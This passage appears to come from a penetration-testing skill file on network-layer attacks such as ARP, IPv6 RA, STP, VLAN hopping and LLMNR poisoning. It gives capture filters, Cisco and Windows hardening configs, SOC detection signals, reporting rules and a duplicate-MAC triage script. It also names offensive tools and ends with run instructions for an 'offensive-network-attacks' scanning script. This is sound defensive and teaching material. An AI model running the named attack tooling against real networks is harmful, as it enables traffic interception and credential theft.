sudo tcpdump -i eth0 -nn 'icmp6 and (ip6[40] == 135 or ip6[40] == 136)'  # NS / NA
sudo tcpdump -i eth0 -nn -e 'ether proto 0x0806 or vlan'          # ARP or any tagged frame
sudo tcpdump -i eth0 -nn -e 'vlan 20'                             # one VLAN's tagged traffic
sudo tcpdump -i eth0 -nn 'udp port 5355 or udp port 137 or udp port 5353'  # LLMNR/NBT-NS/mDNS
sudo tcpdump -i eth0 -nn 'tcp port 179'                           # BGP sessions
sudo tcpdump -i eth0 -nn 'udp port 161 or udp port 162'           # SNMP
sudo tcpdump -i eth0 -nn -e 'ether dst 01:00:0c:cc:cc:cc or ether proto 0x88cc'  # CDP or LLDP
sudo tcpdump -i eth0 -nn -w lab.pcap 'arp or port 67 or icmp6'    # evidence capture to file
```

Wireshark / tshark display filters:

```text
arp.opcode == 2                                   replies only (poison candidates)
arp.duplicate-address-detected                    Wireshark's own duplicate-IP flag
eth.src == 00:0c:29:11:22:33 && arp              one MAC's ARP claims — count the IPs it claims
dhcp.option.dhcp == 2                             DHCP Offers (rogue-server hunt)
dhcp.option.dhcp == 1                             DHCP Discovers (starvation source hunt)
dhcpv6.msgtype == 2                               DHCPv6 Advertise (rogue server)
icmpv6.type == 134                                Router Advertisements
icmpv6.type == 136                                Neighbor Advertisements
icmpv6.nd.ra.router_lifetime == 0                 RA with zero lifetime (rogue-RA DoS pattern)
stp.flags.tc == 1                                 topology-change BPDUs
vlan.id == 20                                     frames tagged VLAN 20
dns.flags.response == 1 && dns.qry.name contains "corp.example"
dns.flags.rcode != 0                              resolution failures (poisoning fallout)
llmnr || nbns || mdns                             fallback-resolution poisoning surface
cdp || lldp || stp                                discovery + topology chatter on an access port
eapol                                             802.1X exchanges
radius.code == 3                                  RADIUS Access-Reject
smb2.cmd == 1                                     SMB2 session setups (relay evidence context)
bgp.type == 2                                     BGP UPDATE messages
snmp.community == "public"                        clear-text default community in use
ntp.priv.reqcode == 42                            legacy monlist-style private requests
```

```bash
# tshark equivalents for scripted evidence extraction
tshark -r lab.pcap -Y 'arp.opcode == 2' -T fields -e frame.time_epoch -e arp.src.proto_ipv4 -e arp.src.hw_mac
tshark -r lab.pcap -Y 'icmpv6.type == 134' -T fields -e ipv6.src -e icmpv6.nd.ra.cur_hop_limit
tshark -r lab.pcap -q -z io,phs                  # protocol hierarchy: what the segment actually runs
```

Filter discipline for evidence: save the *full* capture, report the filter
used to extract every excerpt, and quote frame numbers — a filtered view
with no path back to the full pcap is not retestable evidence.

## Detection & defence playbook — per attack, with configuration

The Defence notes table earlier is the summary; this section is the working
version: the exact configuration shape that implements each control on a
common platform (Cisco IOS / IOS XE switching), the command that proves it
is live, and the detection that should fire during a retest. Adapt syntax
per platform — the control intent transfers even where keywords differ.

### Keystone first: DHCP snooping, then DAI and IP Source Guard

DAI and IP Source Guard have no binding source without DHCP snooping, so
deploy and verify in this order:

```text
! Global, per-VLAN snooping; uplinks to real servers/switches trusted, nothing else
ip dhcp snooping
ip dhcp snooping vlan 10,20
interface GigabitEthernet1/0/48
  description Uplink to core
  ip dhcp snooping trust
interface range GigabitEthernet1/0/1 - 24
  ip dhcp snooping limit rate 15
! DAI on the same VLANs, with logging of drops for the SOC
ip arp inspection vlan 10,20
ip arp inspection log-buffer entries 1024
ip arp inspection log-buffer logs 5 interval 10
interface GigabitEthernet1/0/48
  ip arp inspection trust
! IP Source Guard on access ports (source IP must match the binding)
interface range GigabitEthernet1/0/1 - 24
  ip verify source
! Verification — all three must show state before any retest claim
show ip dhcp snooping
show ip dhcp snooping binding
show ip arp inspection interfaces
show ip verify source
```

For statically addressed servers that never DHCP, snooping learns nothing:
add manual bindings (`ip source binding <mac> vlan 10 <ip> interface
Gi1/0/12`) or DAI ACLs (`arp access-list` + `ip arp inspection filter`),
otherwise DAI will drop the server's legitimate ARP — the outage that makes
teams disable the control. Note which method the estate used in the report.

### Port security and storm control (CAM exhaustion, rogue devices)

```text
interface range GigabitEthernet1/0/1 - 24
  switchport mode access
  switchport port-security
  switchport port-security maximum 3
  switchport port-security violation restrict
  switchport port-security aging time 5
  storm-control broadcast level 1.00
  storm-control multicast level 2.00
  storm-control action trap
show port-security
show port-security address
show storm-control
```

`restrict` (drop + counter + optional trap) is usually the right violation
mode for a first deployment; `shutdown` is stronger evidence in a test but
turns every misbehaving dock/printer into a help-desk ticket, which is why
estates that chose it often quietly revert — record the mode actually found.

### STP guards and trunk hygiene (STP, VLAN hopping)

```text
! Every edge port: PortFast + BPDU Guard; uplinks: Root Guard where a superior
! BPDU from below is never legitimate; negotiation off; native VLAN dedicated
spanning-tree portfast default
spanning-tree portfast bpduguard default
interface range GigabitEthernet1/0/1 - 24
  switchport mode access
  switchport nonegotiate
  spanning-tree bpduguard enable
interface GigabitEthernet1/0/48
  switchport trunk native vlan 999
  switchport trunk allowed vlan 10,20,999
  spanning-tree guard root
vlan dot1q tag native
show spanning-tree summary
show interfaces switchport | include Negotiation
```

VLAN 999 here is a dedicated, unused native VLAN with no SVI and no access
ports — that, plus `nonegotiate`, closes both hopping variants by config.

### IPv6 first-hop security

RA Guard / DHCPv6 Guard host policies are in the IPv6 section; complete the
set with ND inspection and snooping so forged NAs meet the same binding
check ARP meets from DAI:

```text
ipv6 snooping policy HOSTS-V6
  tracking enable
interface range GigabitEthernet1/0/1 - 24
  ipv6 snooping attach-policy HOSTS-V6
show ipv6 snooping first-hop binding
show ipv6 nd inspection
```

### DNS and resolution hardening

- Resolvers: validate DNSSEC (`delv` clean), randomise source ports (on by
  default in BIND/Unbound/Knot — verify, do not assume, on appliances),
  close recursion to non-customers, enable Response Rate Limiting.
- Endpoints: prefer DoT/DoH to a *managed* resolver where the threat model
  is on-path spoofing, and pin that resolver by policy — an unmanaged DoH
  setting that bypasses the estate resolver trades one risk for another
  and blinds DNS logging; record which trade the estate chose.
- Windows fallback protocols off (LLMNR GPO, NBT-NS per interface) and SMB
  signing required — the pair that collapses the Responder-to-relay chain
  at two independent points:

```text
GPO: Computer Configuration > Policies > Administrative Templates >
     Network > DNS Client > "Turn off multicast name resolution" = Enabled
GPO: Computer Configuration > Policies > Windows Settings > Security Settings >
     Local Policies > Security Options >
     "Microsoft network server: Digitally sign communications (always)" = Enabled
     "Microsoft network client: Digitally sign communications (always)" = Enabled
Registry check (LLMNR): HKLM\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient
                        EnableMulticast = 0 (DWORD)
PowerShell check (SMB server signing):
  Get-SmbServerConfiguration | Select-Object RequireSecuritySignature
```

### Detection use-cases to hand the SOC

| Attack | Log / telemetry source | High-fidelity signal |
|---|---|---|
| ARP poisoning | Switch syslog (DAI), arpwatch, Zeek | `%SW_DAI-4-DHCP_SNOOPING_DENY`; one IP flip-flopping between two MACs |
| Rogue DHCP / DHCPv6 | Snooping violations, DHCP server logs | Offer/Advertise from an untrusted port or unknown server ID/DUID |
| Rogue RA | RA Guard drops, host route telemetry | RA on an access port; new default route via link-local on end hosts |
| STP takeover | Switch syslog, NMS topology poll | Root bridge ID change; topology-change counter spike |
| VLAN hopping | Switch syslog, interface state | Access port operational mode becomes trunk; `%DTP-5-TRUNKPORTON` |
| Responder-style poisoning | DNS/LLMNR telemetry, EDR | Single-label query volume; one MAC answering many distinct names |
| mitm6-style takeover | DHCPv6 capture, endpoint config audit | IPv6 DNS server (link-local) appearing on IPv4-only hosts |
| SNMP abuse | Device syslog, NetFlow to UDP 161 | SNMP polls from any source other than the NMS addresses |
| 802.1X/MAB bypass | RADIUS accounting, MAC-move alerts | Known MAC authenticating on a new port/VLAN; auth falls to MAB on a port with a working supplicant population |
| BGP anomaly | Router syslog, BGPStream/IHR (public) | Session state change, prefix-count spike, new origin AS for owned prefixes |

Each use-case should be *exercised* during the engagement where scope
permits: run the lab-scale attack, note whether and when the alert fired,
and report detection latency next to the technique result. A control that
blocks is a pass; a control that only logs is a different, explicitly
stated result; silence is a finding about detection, separate from the
finding about prevention.

## Evidence & reporting

Report every finding in the chain Evidence -> Finding -> Path.

Evidence: the artifacts that prove the fact.

- Packet captures (filtered excerpts plus full capture references) showing the
  crafted frames and the resulting traffic shift.
- Before/after snapshots: victim ARP or neighbor cache, switch CAM table,
  spanning-tree state, routing table, neighbor tables, DHCP lease state.
- Configuration excerpts showing the absent or present control: snooping,
  inspection, guards, authentication, filtering.
- Timestamps aligning the transmission window with the observed state change.

Finding: the precise statement of weakness.

- Name the protocol, the trust assumption, the state changed, and the position
  required. Example shape: "From an access port in VLAN 20, unauthenticated
  gratuitous ARP overwrote lab client gateway entries within seconds; Dynamic
  ARP Inspection is not enabled on the VLAN, so no control intervened."
- State blast radius concretely: hosts, VLANs, or prefixes affected, and the
  duration state persisted after transmissions stopped.
- Separate proven facts from extrapolations. If only adjacency formation was
  proven, do not claim traffic interception.

Path: how the weakness composes into risk.

- Show the chain: position gained, traffic redirected, what that traffic
  carries in this environment, and which compensating controls (encryption,
  802.1X, monitoring) reduce or fail to reduce the consequence.
- Note detection: which logs or counters fired during the test, and their
  latency. A technique that works but alarms immediately is a different risk
  from one that is silent.
- Give remediation mapped to the proven variant: enable the specific guard,
  authentication, or filter, with the segment scope where it is missing.

Severity guidance:

- Gateway or routing control affecting a whole segment rates higher than a
  single host-pair cache poisoning on an isolated lab VLAN.
- Boundary crossing (VLAN hopping, PVLAN bypass) rates by the sensitivity of
  the destination segment actually reached, not the most sensitive segment
  that exists.
- Disclosure-only findings (discovery protocols) rate low and are reported as
  enablers unless paired with a proven follow-on.

## Defence notes

Defences are recorded so findings can be retested and so effective controls
receive credit in the report.

| Attack family | Primary defences | Verification signal |
|---|---|---|
| ARP poisoning | Dynamic ARP Inspection on a DHCP snooping binding table, static entries for critical gateways, IP Source Guard | Spoofed frames dropped with DAI counters incrementing; alert generated |
| IPv6 ND and rogue RA | RA Guard, DHCPv6 Guard, ND inspection, port-level IPv6 first-hop security | Rogue advertisements dropped at the access port; host state unchanged |
| STP manipulation | BPDU Guard on edge ports, Root Guard toward distribution, Loop Guard, PortFast discipline | Port err-disables or BPDU ignored; root remains the designated bridge |
| VLAN hopping | Static access mode, negotiation disabled, native VLAN unused and dedicated, voice/data separation enforced | Trunk never forms from access port; double-tagged frames dropped |
| CAM exhaustion | Port security with sensible MAC limits and violation actions, storm control | Violation counters increment; table stays below capacity |
| DHCP abuse | DHCP snooping with trusted uplinks only, rate limiting on untrusted ports, 802.1X | Offers from access ports dropped; only legitimate server leases clients |
| Routing attacks | Adjacency authentication (keyed, modern algorithms), passive interfaces, prefix filtering, redistribution filters, BGP session protection and RPKI where applicable | Unauthenticated adjacency refused; bogus prefix rejected and logged |
| Redundancy abuse | Group authentication, priority governance, virtual IP monitoring | Unknown claimant cannot join; state change alarms |
| Discovery disclosure | Disable CDP/LLDP on user-facing ports or limit advertised fields, require it only on infrastructure links | Access-port captures contain no platform or voice VLAN detail |
| Cross-cutting | 802.1X port authentication, segmentation, encrypted application protocols, NAC profiling, NetFlow and syslog monitoring of control-plane events | Attacker position is harder to obtain, effects are contained, and events are detected quickly |

Note the layering point for clients: no single control covers all families,
but DHCP snooping is a keystone: DAI and IP Source Guard both depend on its
binding table, so its absence usually explains several findings at once.

## Common mistakes

- Flooding by default: running classic utilities at their default rates and
  disrupting the segment, when a handful of frames would have proven the point.
- Claiming interception from poisoning alone: a changed cache is position, not
  yet intercepted content; report exactly the step proven.
- Forgetting to enable forwarding, converting a poisoning proof into an
  unplanned denial of service against the victim.
- Trusting the attack tool's success banner without checking victim-side state.
- Testing STP or gateway takeover on production without a window and rollback.
- Ignoring IPv6: hardening IPv4 while a rogue RA silently wins the preferred
  path, or the reverse.
- Reporting VLAN hopping from a trunk port that was intentionally a trunk.
- Conflating routing adjacency, acceptance, and propagation into one claim.
- Leaving poisoned state behind: not verifying caches, tables, and topology
  returned to baseline at the end of the test.
- Treating a control's presence in configuration as proof it works, without
  observing it block or log the test traffic.
- Exhausting a real DHCP pool or CAM table to prove a point that a lab pool
  or switch counters would have proven safely.
- Writing findings without the position required, making a same-segment flaw
  sound remotely exploitable.


## Worked walkthrough: neighbour-table triage on an isolated lab segment

> [!CAUTION]
> This walkthrough is observation only, on a lab segment the tester
> owns: three lab hosts, no poisoning traffic, no production VLAN.
> It teaches the evidence habit — baseline first, anomaly second,
> conclusion last — that every active technique in this skill
> depends on.

**Setup.** Lab hosts `192.168.10.1` (gateway), `192.168.10.50`
(victim), and `192.168.10.99` (tester) on an isolated segment.
Record the baseline neighbour table on the tester and, with the
owner's permission, on the victim:

```bash
ip neigh show dev eth0 | tee neigh-baseline.txt
# Capture only ARP on the lab segment while the owner runs their test
sudo tcpdump -i eth0 -nn -c 50 arp
```

**Triage.** Save this as `neigh_check.py`. It flags any MAC address
claiming more than one IP in saved `ip neigh` output — the shape
ARP poisoning leaves in a neighbour table, and also the shape a
legitimate proxy-ARP or failover configuration can leave, which is
why it says "investigate", not "attack".

```python
#!/usr/bin/env python3
"""Flag duplicate MACs in saved `ip neigh` output (lab evidence triage)."""
import collections, re, sys
macs = collections.defaultdict(list)
for line in open(sys.argv[1]):
    m = re.search(r"^(\S+).*lladdr ([0-9a-f:]{17})", line)
    if m: macs[m.group(2)].append(m.group(1))
for mac, ips in sorted(macs.items()):
    flag = "  <-- shared MAC: investigate" if len(ips) > 1 else ""
    print(mac, ", ".join(ips), flag)
```

```bash
python3 neigh_check.py neigh-baseline.txt
```

Verified against a fixture table in which the gateway and victim
addresses share one MAC: the script prints that MAC with both
addresses and the investigate flag, and lists the tester's own MAC
unflagged. In the engagement, the workflow is: baseline table
before any active step, table during the owner's controlled test,
table after rollback, each timestamped and tied to the capture. A
shared-MAC row that appears only during the test window, corroborated
by gratuitous ARP in the capture and by the switch's Dynamic ARP
Inspection counters where available, is evidence. A shared-MAC row
in the baseline is a configuration question for the owner, reported
as such. Never promote the script's flag alone into a finding.

## Self-check

Before closing an engagement using this skill, confirm every item:

- [ ] Authorization record completed before any crafted frame was transmitted.
- [ ] Target segments, VLANs, and protocols all match the recorded scope.
- [ ] Passive baseline captured before active testing began.
- [ ] Each technique run at the minimum rate that proves the effect.
- [ ] Victim-side or switch-side state verified, not only tool output.
- [ ] Lab or window used for STP, gateway takeover, and exhaustion proofs.
- [ ] Controls tested as found, and effective controls credited in the report.
- [ ] Forwarding state restored and baseline re-verified after each test.
- [ ] IPv4 and IPv6 variants both considered for resolution and gateway tests.
- [ ] Findings written as Evidence -> Finding -> Path with blast radius stated.
- [ ] Proven steps separated from extrapolated impact in every finding.
- [ ] No production pool, table, or gateway was degraded beyond the agreed window.
- [ ] Captures and table snapshots retained with timestamps for retest.
- [ ] Each finding includes a replay description precise enough for fix verification.

## Sources & references

Protocol specifications:

- RFC 826 — An Ethernet Address Resolution Protocol (ARP).
- RFC 1034 / RFC 1035 — Domain Names: Concepts and Facilities / Implementation
  and Specification (DNS); RFC 4033–4035 — DNS Security Extensions (DNSSEC);
  RFC 8484 — DNS Queries over HTTPS (DoH); RFC 7858 — DNS over TLS (DoT).
- RFC 2131 — Dynamic Host Configuration Protocol (DHCP); RFC 8415 — DHCP for
  IPv6 (DHCPv6, obsoletes RFC 3315).
- RFC 4861 — Neighbor Discovery for IP version 6; RFC 4862 — IPv6 Stateless
  Address Autoconfiguration; RFC 3971 — SEcure Neighbor Discovery (SEND);
  RFC 6105 — IPv6 Router Advertisement Guard; RFC 8106 — IPv6 RA Options for
  DNS Configuration; RFC 7113 — Implementation Advice for IPv6 RA Guard;
  RFC 9098 — Operational Implications of IPv6 Packets with Extension Headers.
- RFC 4271 — A Border Gateway Protocol 4 (BGP-4); RFC 2385 — Protection of
  BGP Sessions via the TCP MD5 Signature Option; RFC 5925 — The TCP
  Authentication Option (TCP-AO); RFC 5082 — The Generalized TTL Security
  Mechanism (GTSM); RFC 6480 — An Infrastructure to Support Secure Internet
  Routing (RPKI).
- IEEE 802.1Q — Virtual Bridged Local Area Networks (VLAN tagging);
  IEEE 802.1AB — Station and Media Access Control Connectivity Discovery
  (LLDP); IEEE 802.1X-2020 — Port-Based Network Access Control;
  IEEE 802.1D / 802.1w — Spanning Tree / Rapid Spanning Tree.
- CVE-2013-5211 — NTP `monlist` amplification vulnerability (NVD entry).

Threat and technique references:

- MITRE ATT&CK — T1557.001 Adversary-in-the-Middle: LLMNR/NBT-NS Poisoning
  and SMB Relay; T1557 Adversary-in-the-Middle (parent technique);
  T1040 Network Sniffing; T1135 Network Share Discovery (context for
  post-position discovery). https://attack.mitre.org
- Fox-IT / Dirk-jan Mollema — "Exploiting Windows' IPv6 implementation for
  fun and profit" (mitm6 design write-up), https://blog.fox-it.com and the
  mitm6 repository, https://github.com/dirkjanm/mitm6

Tool documentation (consulted for exact flags, module names, and modes):

- Responder — https://github.com/lgandx/Responder (`Responder.py -h`,
  `Responder.conf`); Kali tool page for the packaged invocation and log paths.
- bettercap — module and caplet documentation, https://www.bettercap.org
  (`arp.spoof`, `dns.spoof`, `dhcp6.spoof`, `net.probe`, `net.sniff`).
- Scapy — packet construction and `sendp`/`sniff` documentation,
  https://scapy.readthedocs.io
- THC-IPv6 (van Hauser / THC) — `fake_router6`, `parasite6`, `flood_router6`
  tool suite documentation.
- Yersinia — STP, DHCP, DTP, CDP, HSRP, VRRP attack-mode documentation,
  https://github.com/tomac/yersinia
- Impacket — `ntlmrelayx.py` usage and target-file format,
  https://github.com/fortra/impacket
- dnschef — fake-DNS proxy documentation, https://github.com/iphelix/dnschef
- FRRouting — `vtysh` / bgpd configuration guide, https://docs.frrouting.org

Vendor hardening guidance:

- Cisco — "DHCP Snooping, Dynamic ARP Inspection, and IP Source Guard"
  configuration guides (Catalyst IOS / IOS XE); "IPv6 First-Hop Security"
  configuration guide (RA Guard, DHCPv6 Guard, IPv6 Snooping); PortFast /
  BPDU Guard / Root Guard spanning-tree configuration guidance; SNMPv3
  configuration guidance (IOS XE).
- Microsoft — Group Policy: "Turn off multicast name resolution" (LLMNR);
  SMB signing requirements and `RequireSecuritySignature`; LDAP signing and
  channel-binding guidance for domain controllers.
- BCP 38 / RFC 2827 — Network Ingress Filtering (source-address validation,
  the anti-spoofing control behind amplification defence).

---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*

<!-- usage:start -->


## Paket skrip — cara pakai

offensive-network-attacks - service fingerprinting and attack planning.

**Prasyarat:** Python 3.9+ dan repo ini sudah di-clone. Tidak ada dependensi
eksternal; semua modul memakai stdlib. Skrip berjalan sama di Android (Termux atau
Harness), Linux, macOS dan Windows — shell dan path dipilih otomatis lewat
`mred.sysinfo`.

Berkas alat: `scripts/offensive_network.py`

### Langkah 1 — cek alatnya ada

```bash
python3 tools/muse-run.py network --help
```

Sinopsis: `usage: offensive_network [-h] [--only [ONLY ...]] [--timeout TIMEOUT] [--evidence EVIDENCE] host`

### Langkah 2 — jalankan dari root repo

```bash
python3 tools/muse-run.py network 10.0.0.5
```

Tambahkan `--evidence ./evidence` untuk menyimpan bukti JSONL/TSV berstempel
waktu. Semua temuan yang mau masuk laporan harus lewat folder ini.

```bash
python3 tools/muse-run.py network --evidence ./evidence
```

### Langkah 3 — baca hasilnya

- exit code `0` = alat selesai, bukan berarti target rentan
- exit code `1` = gagal jalan (argumen salah, target tidak merespons, atau nol temuan)
- output manusia ada di stdout, bukti mesin ada di `evidence/`

### Opsi

| Opsi | Arti |
|---|---|
| `--help` | show this help message and exit |
| `--timeout TIMEOUT` | — |
| `--evidence EVIDENCE` | — |

### Kalau gagal

| Gejala | Penyebab | Tindakan |
|---|---|---|
| `tidak ada script` | nama salah | `python3 tools/muse-run.py --list` |
| timeout | target lambat / filter | naikkan `--timeout`, pakai proxy |
| `ModuleNotFoundError: mred` | dijalankan bukan dari root | `cd` ke root repo |
| nol temuan | bisa jadi target aman | cek manual sebelum menyimpulkan |
<!-- usage:end -->
